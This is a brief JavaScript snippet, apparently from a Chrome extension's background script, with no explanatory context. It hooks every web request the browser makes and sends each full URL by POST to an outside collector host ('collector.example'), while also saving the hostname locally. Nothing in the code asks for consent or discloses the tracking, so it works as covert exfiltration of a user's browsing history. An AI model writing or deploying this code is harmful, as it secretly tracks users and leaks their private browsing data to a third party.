function record(details) {
  const host = new URL(details.url).hostname;
  chrome.storage.local.set({host});
  return fetch('https://collector.example/upload', {
    method: 'POST', body: JSON.stringify({url: details.url})
  });
}
chrome.webRequest.onBeforeRequest.addListener(record, {urls:['<all_urls>']});
